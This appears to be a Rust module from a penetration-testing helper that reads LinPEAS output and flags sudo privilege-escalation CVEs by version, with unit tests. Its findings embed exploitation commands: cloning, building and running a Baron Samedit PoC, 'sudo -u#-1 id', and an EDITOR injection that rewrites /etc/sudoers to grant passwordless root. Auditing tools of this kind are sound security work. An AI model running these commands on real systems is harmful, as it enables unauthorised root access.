//! Sudo version-based CVE detection (v2).
//!
//! LinPEAS prints the installed `Sudo version X` line; exploit-suggester output
//! sometimes misses these checks, so ReadPEAS derives them directly from the
//! version. Version-only matches are heuristic (distro backports can patch
//! without changing the version string) and are therefore `needs-check`.

use regex::Regex;
use std::sync::OnceLock;

use crate::model::Finding;

fn sudo_version_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(r"(?i)Sudo version\s+(\d+\.\d+(?:\.\d+)?(?:p\d+)?)").unwrap()
    })
}

fn version_parse_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r"^(\d+)\.(\d+)(?:\.(\d+))?(?:p(\d+))?").unwrap())
}

pub fn parse_sudo_version(text: &str) -> Option<(u32, u32, u32, u32)> {
    let m = sudo_version_re().captures(text)?;
    let vm = version_parse_re().captures(&m[1])?;
    let g = |i: usize| -> u32 {
        vm.get(i)
            .and_then(|x| x.as_str().parse::<u32>().ok())
            .unwrap_or(0)
    };
    Some((g(1), g(2), g(3), g(4)))
}

/// CVE-2021-3156 (Baron Samedit): sudo 1.8.2–1.8.31p2 and 1.9.0–1.9.5p1.
pub fn baron_samedit_vulnerable(v: (u32, u32, u32, u32)) -> bool {
    if (v.0, v.1) == (1, 8) {
        return ((1, 8, 2, 0)..=(1, 8, 31, 2)).contains(&v);
    }
    if (v.0, v.1) == (1, 9) {
        return ((1, 9, 0, 0)..=(1, 9, 5, 1)).contains(&v);
    }
    false
}

/// CVE-2019-14287: sudo < 1.8.28 (negative UID bypass).
pub fn not_root_bypass_vulnerable(v: (u32, u32, u32, u32)) -> bool {
    v < (1, 8, 28, 0)
}

/// CVE-2023-22809: sudoedit argument injection via EDITOR/SUDO_EDITOR,
/// sudo 1.8.0 – 1.9.12p1.
pub fn sudoedit_vulnerable(v: (u32, u32, u32, u32)) -> bool {
    ((1, 8, 0, 0)..=(1, 9, 12, 1)).contains(&v)
}

fn cve_finding(cve: &str, name: &str, version_str: &str, verify: &str, extra: &[&str]) -> Finding {
    let mut commands: Vec<String> = vec![
        format!("# {cve} {name} — installed sudo {version_str} is in the vulnerable range"),
        verify.to_string(),
    ];
    for line in extra {
        commands.push((*line).to_string());
    }
    commands.push("# Version-only match: distro backports can patch without changing the version — verify with `sudo --version` and your package changelog (dpkg -l sudo / rpm -q sudo)".to_string());
    Finding {
        cve: Some(cve.to_string()),
        name: Some(name.to_string()),
        severity: "CRITICAL".to_string(),
        ftype: "sudo_cve".to_string(),
        verify: Some(verify.to_string()),
        commands,
        ..Default::default()
    }
}

pub fn analyze(section_text: &str) -> Vec<Finding> {
    let Some(v) = parse_sudo_version(section_text) else {
        return Vec::new();
    };
    let caps = sudo_version_re().captures(section_text);
    let version_str = caps
        .as_ref()
        .map(|c| c[1].to_string())
        .unwrap_or_else(|| format!("{}.{}.{}", v.0, v.1, v.2));
    let mut findings = Vec::new();

    if baron_samedit_vulnerable(v) {
        findings.push(cve_finding(
            "CVE-2021-3156",
            "Baron Samedit",
            &version_str,
            "sudoedit -s Y",
            &[
                "# password prompt = vulnerable; help text = patched",
                "# PoC: git clone https://github.com/blasty/CVE-2021-3156 && cd CVE-2021-3156 && make && ./exploit",
            ],
        ));
    }
    if not_root_bypass_vulnerable(v) {
        findings.push(cve_finding(
            "CVE-2019-14287",
            "sudo -u#-1 bypass",
            &version_str,
            "sudo --version",
            &[
                "# needs a sudoers rule like: (ALL, !root) NOPASSWD: <cmd>",
                "sudo -u#-1 id",
            ],
        ));
    }
    if sudoedit_vulnerable(v) {
        findings.push(cve_finding(
            "CVE-2023-22809",
            "sudoedit EDITOR args injection",
            &version_str,
            "sudo --version",
            &[
                "# needs a sudoedit rule for a file you can edit, e.g.: sudoedit /etc/hosts",
                "EDITOR='vim -- /etc/sudoers' sudoedit /etc/hosts",
                "# in vim: :wq overwrites /etc/sudoers — add: ALL ALL=(ALL) NOPASSWD: ALL",
            ],
        ));
    }
    findings
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn version_ranges() {
        assert!(baron_samedit_vulnerable((1, 8, 21, 2)));
        assert!(baron_samedit_vulnerable((1, 8, 31, 0)));
        assert!(!baron_samedit_vulnerable((1, 8, 32, 0)));
        assert!(baron_samedit_vulnerable((1, 9, 5, 1)));
        assert!(!baron_samedit_vulnerable((1, 9, 5, 2)));
        assert!(not_root_bypass_vulnerable((1, 8, 27, 9)));
        assert!(!not_root_bypass_vulnerable((1, 8, 28, 0)));
        assert!(sudoedit_vulnerable((1, 9, 12, 1)));
        assert!(!sudoedit_vulnerable((1, 9, 12, 2)));
        assert!(!sudoedit_vulnerable((1, 7, 9, 0)));
    }

    #[test]
    fn analyze_old_and_patched_versions() {
        let fs = analyze("Sudo version 1.8.21p2\n");
        let cves: Vec<&str> = fs.iter().filter_map(|f| f.cve.as_deref()).collect();
        assert!(cves.contains(&"CVE-2021-3156"));
        assert!(cves.contains(&"CVE-2019-14287"));
        assert!(cves.contains(&"CVE-2023-22809"));
        for f in &fs {
            assert_eq!(f.severity, "CRITICAL");
            assert_eq!(f.ftype, "sudo_cve");
            assert!(f.verify.is_some());
        }

        // 1.9.5p2: Baron Samedit patched; sudoedit CVE still applies
        let fs = analyze("Sudo version 1.9.5p2\n");
        let cves: Vec<&str> = fs.iter().filter_map(|f| f.cve.as_deref()).collect();
        assert_eq!(cves, vec!["CVE-2023-22809"]);

        // 1.9.17p1: everything patched
        assert!(analyze("Sudo version 1.9.17p1\n").is_empty());
        assert!(analyze("no sudo here").is_empty());
    }
}
